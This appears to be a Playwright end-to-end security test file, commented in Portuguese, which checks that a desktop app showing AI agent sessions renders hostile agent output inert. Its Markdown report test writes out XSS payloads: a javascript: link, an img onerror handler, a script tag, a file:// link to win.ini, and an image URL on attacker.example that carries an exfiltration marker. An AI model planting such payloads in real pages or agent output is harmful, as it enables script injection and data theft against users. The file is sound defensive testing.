// SR-154 (suite E2E de XSS), SR-105 (Markdown sem HTML cru, links só https, imagem remota vira texto) e SR-108 (arquivo
// escrito por ferramenta nunca é HTML/SVG/PDF no renderer) do threat model v1.2; RD-01, RD-02, RD-03, RD-07, RD-08.
//
// 36 vetores (helpers/hostile-data.ts) entram pelo pipeline REAL (spool -> ingestor -> banco -> push -> renderer) em todas
// as superfícies que uma sessão externa alcança: prompt do usuário (balão do TechLead), briefing e descrição da tarefa
// (Agent), comando Bash, caminho e conteúdo de arquivo escrito (.svg com script), relatório do agente (Markdown) e mensagem
// de erro de ferramenta. A sentinela `window.__xss` nunca pode ser chamada, o DOM não pode ganhar script/on*/frame/objeto/
// recurso externo, e nenhuma requisição pode sair do app. Superfícies hospedadas (cartão de permissão, AskUserQuestion,
// plano) estão em hosted-cards.spec.ts.
//
// Os índices são os da fixture landing-pequena (iguais aos do F1): 1 prompt, 91 Agent do lead-design (briefing do
// "Marca e Artes"), 118 Write do "Marca e Artes", 127 Bash do "Marca e Artes", 241 fim do "Marca e Artes" (relatório),
// 498 erro de Read do "UI".
import {
  agentList,
  agentPanel,
  agentRow,
  openSessionFromBuilding,
  sessionCardLink,
  waitForRuntime,
} from '../../helpers/app.ts';
import { loadFixture } from '../../../fixtures/qa/to-spool.ts';
import { expect, test } from '../../helpers/fixtures.ts';
import {
  HOSTILE_SVG,
  render,
  renderAll,
  sentinelCall,
  TROJAN_COMMAND,
  XSS_VECTORS,
  type XssVector,
} from '../../helpers/hostile-data.ts';
import {
  expandAll,
  expectInert,
  installSentinel,
  markDomBaseline,
  monitorRequests,
  patchToolInput,
  unsafeCharsInText,
  writePatchedSpool,
  type PayloadPatch,
} from '../../helpers/hostile.ts';

function vectorAt(index: number): XssVector {
  const found = XSS_VECTORS[index];
  if (found === undefined) throw new RangeError(`no vector ${String(index)}`);
  return found;
}

const PROJECT = 'cafe-aurora';
const AT = { prompt: 1, briefing: 91, write: 118, bash: 127, ended: 241, error: 498 } as const;
const SVG_PATH =
  'C:\\Users\\usuario\\projetos\\cafe-aurora\\packages\\design-tokens\\src\\logo-hostil.svg';

function surfacePatches(report: string): Map<number, PayloadPatch> {
  return new Map<number, PayloadPatch>([
    [
      AT.prompt,
      (payload) => {
        payload.prompt = `/techlead ${renderAll()}`;
      },
    ],
    [
      AT.briefing,
      patchToolInput({
        description: XSS_VECTORS.slice(0, 6).map(render).join(' '),
        prompt: `Leia o briefing.\n\n${renderAll()}`,
      }),
    ],
    [AT.write, patchToolInput({ file_path: SVG_PATH, content: HOSTILE_SVG })],
    [AT.bash, patchToolInput({ command: `${TROJAN_COMMAND} ; ${render(vectorAt(1))}` })],
    [
      AT.ended,
      (payload) => {
        payload.last_assistant_message = `STATUS: CONCLUIDO\n\n${report}`;
      },
    ],
    [
      AT.error,
      (payload) => {
        payload.error = renderAll();
      },
    ],
  ]);
}

test.describe('XSS: o conteúdo de um agente é dado, nunca código (SR-154, SR-105, SR-108)', () => {
  test('SR-154 - 36 vetores em todas as superfícies de uma sessão externa: nada executa, nada sai do app', async ({
    desktop,
  }) => {
    test.setTimeout(120_000);
    const { page, sandbox } = desktop;
    expect(XSS_VECTORS.length).toBeGreaterThanOrEqual(30);
    await waitForRuntime(page);
    await installSentinel(page);
    await markDomBaseline(page);
    const monitor = monitorRequests(page);

    // Os dados hostis chegam com o app ABERTO e a linha de base já tirada: tudo o que aparecer depois é novo.
    await writePatchedSpool(
      sandbox,
      loadFixture('landing-pequena'),
      AT.error,
      surfacePatches(renderAll()),
    );
    await expect(sessionCardLink(page, PROJECT)).toBeVisible();
    await expectInert(page, monitor, 'prédio');

    await openSessionFromBuilding(page, PROJECT);
    await expect(agentRow(page, 'Marca e Artes')).toBeVisible();
    await expect(agentRow(page, 'UI')).toBeVisible();
    await expectInert(page, monitor, 'lista de agentes e cena');

    // Painel do "Marca e Artes": briefing (Agent), comando Bash, arquivo .svg, relatório.
    await agentRow(page, 'Marca e Artes').click();
    const panel = agentPanel(page, 'Marca e Artes');
    await expect(panel).toBeVisible();
    await expandAll(page, '[role="complementary"]');
    await expect(
      panel.getByRole('figure', { name: 'Briefing do Lead de Design, conteúdo de fora do app' }),
    ).toContainText('v01');
    await expectInert(page, monitor, 'painel: briefing e linha do tempo');

    await panel.getByRole('button', { name: 'Relatório' }).click();
    await expect(panel.getByText(/^STATUS: CONCLUIDO/)).toBeVisible();
    await expandAll(page, '[role="complementary"]');
    await expectInert(page, monitor, 'painel: relatório (Markdown)');

    // SR-108: o .svg é um nome na lista de arquivos (texto); o script dele não existe fora de texto.
    const filesToggle = panel.getByRole('button', { name: /^Arquivos/ });
    if ((await filesToggle.getAttribute('aria-expanded')) !== 'true') await filesToggle.click();
    await expect(panel).toContainText('logo-hostil.svg');
    await expect(
      page.locator('img[src$=".svg"], img[src^="file:"], img[src^="data:image/svg"]'),
    ).toHaveCount(0);
    await expect(page.locator('svg script, svg foreignObject')).toHaveCount(0);
    await expectInert(page, monitor, 'painel: arquivos (SR-108)');

    // Painel do TechLead: o prompt do usuário (balão e linha do tempo).
    await agentRow(page, 'TechLead').click();
    await expect(agentPanel(page, 'TechLead')).toBeVisible();
    await expandAll(page, '[role="complementary"]');
    await expectInert(page, monitor, 'painel do TechLead: prompt');

    // Painel do "UI": mensagem de erro da ferramenta.
    await agentRow(page, 'UI').click();
    await expect(agentPanel(page, 'UI')).toBeVisible();
    await expandAll(page, '[role="complementary"]');
    await expectInert(page, monitor, 'painel do UI: erro de ferramenta');

    // Caracteres de controle e bidi do comando Bash nunca chegam ao texto visível (SR-107 também vale aqui).
    expect(
      await unsafeCharsInText(page),
      'caracteres bidi/largura zero/controle no texto visível',
    ).toEqual([]);
    await expect(agentList(page)).toBeVisible();
  });

  test('SR-105 - Markdown do relatório: só links https, esquemas perigosos viram texto, imagem remota não é requisitada', async ({
    desktop,
  }) => {
    test.setTimeout(90_000);
    const { page, sandbox } = desktop;
    await waitForRuntime(page);
    await installSentinel(page);
    await markDomBaseline(page);
    const monitor = monitorRequests(page);

    const report = [
      '## Resultado',
      '',
      '[ok](https://example.com/ok) [js](javascript:' +
        sentinelCall('l1') +
        ') [dt](data:text/html,x) [fl](file:///C:/Windows/win.ini)',
      '',
      '![img](https://attacker.example/p.png?k=EXFILTRACAO) ![dd](data:image/png;base64,AAAA)',
      '',
      '<img src=x onerror="' +
        sentinelCall('l2') +
        '"> <script>' +
        sentinelCall('l3') +
        '</script>',
    ].join('\n');
    await writePatchedSpool(
      sandbox,
      loadFixture('landing-pequena'),
      AT.ended,
      surfacePatches(report),
    );
    await expect(sessionCardLink(page, PROJECT)).toBeVisible();
    await openSessionFromBuilding(page, PROJECT);
    await agentRow(page, 'Marca e Artes').click();
    const panel = agentPanel(page, 'Marca e Artes');
    await panel.getByRole('button', { name: 'Relatório' }).click();
    await expect(panel.getByText(/^STATUS: CONCLUIDO/)).toBeVisible();
    await expect(panel).toContainText('Resultado');

    // Os rótulos dos links existem como texto; só o de https é um link. O resto não é âncora nem botão.
    await expect(panel).toContainText('ok');
    const hrefs = await panel
      .locator('a[href]')
      .filter({ hasText: /^(ok|js|dt|fl|img|dd)$/ })
      .evaluateAll((anchors) => anchors.map((a) => a.getAttribute('href') ?? ''));
    for (const href of hrefs) expect(href, 'link renderizado no relatório').toMatch(/^https:\/\//);
    for (const label of ['js', 'dt', 'fl', 'dd']) {
      await expect(
        panel.locator('a,button').filter({ hasText: new RegExp(`^${label}$`) }),
        `"${label}" não pode ser link nem botão`,
      ).toHaveCount(0);
    }
    // Nenhuma imagem no relatório (RD-03): a remota virou texto/link e a requisição nunca saiu.
    await expect(panel.locator('img')).toHaveCount(0);
    await expectInert(page, monitor, 'relatório com links e imagens');
  });
});
